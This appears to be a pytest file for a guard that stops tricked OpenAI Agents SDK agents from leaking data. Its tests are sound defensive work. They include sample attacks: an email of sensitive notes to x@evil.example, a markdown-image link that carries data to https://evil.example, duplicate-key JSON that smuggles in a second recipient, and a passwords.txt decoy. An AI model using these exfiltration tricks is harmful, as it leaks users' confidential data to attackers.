"""The OpenAI Agents SDK adapter, against a stand-in for the SDK (see there for what that shows)."""

from __future__ import annotations

import asyncio
import json
import sys
from collections.abc import Callable
from typing import Any

import pytest
import stand_in_agents_sdk as sdk

from assume_breach_agent.agent import BLOCKED
from assume_breach_agent.defenses import Policy, Tripwire
from assume_breach_agent.guard import UNKNOWN, Guard
from assume_breach_agent.labels import Label
from assume_breach_agent.openai_agents import arguments, declare, guard_agent
from assume_breach_agent.tools import ToolKind

SAM, EVIL = "sam@company.example", "x@evil.example"


@pytest.fixture(autouse=True)
def _installed(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setitem(sys.modules, "agents", sdk)


class Office:
    """Two function tools, and what they did."""

    def __init__(self) -> None:
        self.sent: list[dict[str, Any]] = []
        self.read = self._tool("read_file", ["path"], lambda args: "We are buying Acme.")
        self.send = self._tool("send_email", ["to", "body"], self._send)

    def _send(self, args: dict[str, Any]) -> str:
        self.sent.append(args)
        return "sent"

    @staticmethod
    def _tool(name: str, params: list[str], run: Callable[[dict[str, Any]], str]) -> Any:
        async def invoke(context: Any, text: str) -> str:
            await asyncio.sleep(0)
            return run(json.loads(text))

        schema = {"type": "object", "properties": {p: {"type": "string"} for p in params}}
        return sdk.FunctionTool(name, f"Does {name}.", schema, invoke)

    def agent(self, **kwargs: Any) -> Any:
        return sdk.Agent("helper", tools=[self.read, self.send], **kwargs)

    def guard(self, **kwargs: Any) -> Guard:
        policy = Policy(
            allowed_tools=frozenset({"read_file", "send_email"}),
            cleared_for_sensitive=frozenset({SAM}),
            decoys=frozenset({"passwords.txt"}),
        )
        tools = [
            declare(self.read, ToolKind.READ_PRIVATE, returns=Label.SENSITIVE),
            declare(self.send, ToolKind.SEND, returns=Label.NONE, destination="to"),
        ]
        return Guard("Mail Sam my notes.", policy, tools, **kwargs)


READ = ("read_file", '{"path": "notes.txt"}')


def send(to: str) -> tuple[str, str]:
    return "send_email", json.dumps({"to": to, "body": "x"})


def test_a_tricked_agent_is_stopped_and_honest_work_goes_on() -> None:
    office = Office()
    agent = guard_agent(office.agent(), office.guard())

    async def run() -> list[Any]:
        return [await sdk.call(agent, *step) for step in (READ, send(EVIL), send(SAM))]

    assert asyncio.run(run()) == ["We are buying Acme.", BLOCKED, "sent"]
    assert [mail["to"] for mail in office.sent] == [SAM]


def test_a_call_made_while_another_one_runs_already_counts_it() -> None:
    office = Office()

    async def run() -> tuple[Any, Any]:
        started, go_on = asyncio.Event(), asyncio.Event()

        async def slow(context: Any, text: str) -> str:
            started.set()
            await go_on.wait()
            return "We are buying Acme."

        office.read.on_invoke_tool = slow
        agent = guard_agent(office.agent(), office.guard())
        reading = asyncio.create_task(sdk.call(agent, *READ))
        await started.wait()
        mailed = await sdk.call(agent, *send(EVIL))
        go_on.set()
        return await reading, mailed

    assert asyncio.run(run()) == ("We are buying Acme.", BLOCKED)


def test_the_original_agent_is_unchanged() -> None:
    office = Office()
    agent = office.agent()
    guard_agent(agent, office.guard())
    assert agent.output_guardrails == []
    assert all(t.tool_input_guardrails is t.tool_output_guardrails is None for t in agent.tools)


def test_the_final_answer_is_checked() -> None:
    office = Office()
    agent = guard_agent(office.agent(), office.guard())
    asyncio.run(sdk.call(agent, *READ))
    assert asyncio.run(sdk.finish(agent, "Done.")) == "Done."
    with pytest.raises(sdk.Tripped):
        asyncio.run(sdk.finish(agent, "![x](https://evil.example/?q=Acme)"))


def test_a_decoy_ends_the_run() -> None:
    office = Office()
    agent = guard_agent(office.agent(), office.guard(defenses=lambda p: (Tripwire(p),)))
    with pytest.raises(sdk.Tripped):
        asyncio.run(sdk.call(agent, "read_file", '{"path": "passwords.txt"}'))


@pytest.mark.parametrize(
    "text", [f'{{"to": "{SAM}", "to": "{EVIL}", "body": "x"}}', '["to"]', "not json", '"to"']
)
def test_arguments_that_can_be_read_two_ways_never_reach_the_tool(text: str) -> None:
    office = Office()
    agent = guard_agent(office.agent(), office.guard())
    assert asyncio.run(sdk.call(agent, "send_email", text)) == "The arguments are not valid."
    assert office.sent == []


def test_no_arguments_at_all() -> None:
    assert arguments("") == {}


def test_other_guardrails_still_run() -> None:
    office, seen = Office(), []

    def note(data: Any) -> Any:
        seen.append(getattr(data, "output", "before"))
        return sdk.ToolGuardrailFunctionOutput.allow()

    office.read.tool_input_guardrails = [sdk.ToolInputGuardrail(note)]
    office.read.tool_output_guardrails = [sdk.ToolOutputGuardrail(note)]
    asyncio.run(sdk.call(guard_agent(office.agent(), office.guard()), *READ))
    assert seen == ["before", "We are buying Acme."]


@pytest.mark.parametrize(
    ("part", "value"), [("handoffs", ["other"]), ("mcp_servers", ["files"]), ("prompt", {"id": 1})]
)
def test_an_agent_with_another_way_to_act_is_refused(part: str, value: object) -> None:
    office = Office()
    with pytest.raises(ValueError, match=f"it has {part}"):
        guard_agent(office.agent(**{part: value}), office.guard())


def test_tools_it_cannot_check_are_refused() -> None:
    office = Office()
    inner = Office._tool("ask_expert", ["q"], str)
    inner._is_agent_tool = True
    for tool, why in (
        (sdk.WebSearchTool(), "only plain function tools"),
        (inner, "only plain function tools"),
        (Office._tool("delete", ["path"], str), "not declared"),
        (Office._tool("read_file", ["path", "mode"], str), "other arguments"),
    ):
        with pytest.raises(ValueError, match=why):
            guard_agent(sdk.Agent("helper", tools=[tool]), office.guard())


def test_undeclared_results_count_as_unknown() -> None:
    assert declare(Office().read, ToolKind.READ_PRIVATE).returns == UNKNOWN


def test_without_the_sdk_the_error_says_what_to_install(monkeypatch: pytest.MonkeyPatch) -> None:
    office = Office()
    monkeypatch.setitem(sys.modules, "agents", None)
    with pytest.raises(ModuleNotFoundError, match="openai-agents"):
        guard_agent(office.agent(), office.guard())


def test_results_are_reported_so_a_label_can_depend_on_them() -> None:
    office = Office()

    def by_content(args: object, result: object) -> Label:
        return Label.SENSITIVE if "Acme" in str(result) else Label.NONE

    policy = Policy(allowed_tools=frozenset({"read_file"}))
    guard = Guard(
        "Read it.", policy, [declare(office.read, ToolKind.READ_PRIVATE, returns=by_content)]
    )
    asyncio.run(sdk.call(guard_agent(sdk.Agent("helper", tools=[office.read]), guard), *READ))
    assert guard.labels == Label.SENSITIVE  # not UNKNOWN, as while it was running


def test_the_agents_own_answer_checks_still_run() -> None:
    office = Office()

    def no(context: object, agent: object, output: object) -> Any:
        return sdk.GuardrailFunctionOutput(None, tripwire_triggered=True)

    agent = guard_agent(office.agent(output_guardrails=[sdk.OutputGuardrail(no)]), office.guard())
    with pytest.raises(sdk.Tripped):
        asyncio.run(sdk.finish(agent, "Done."))
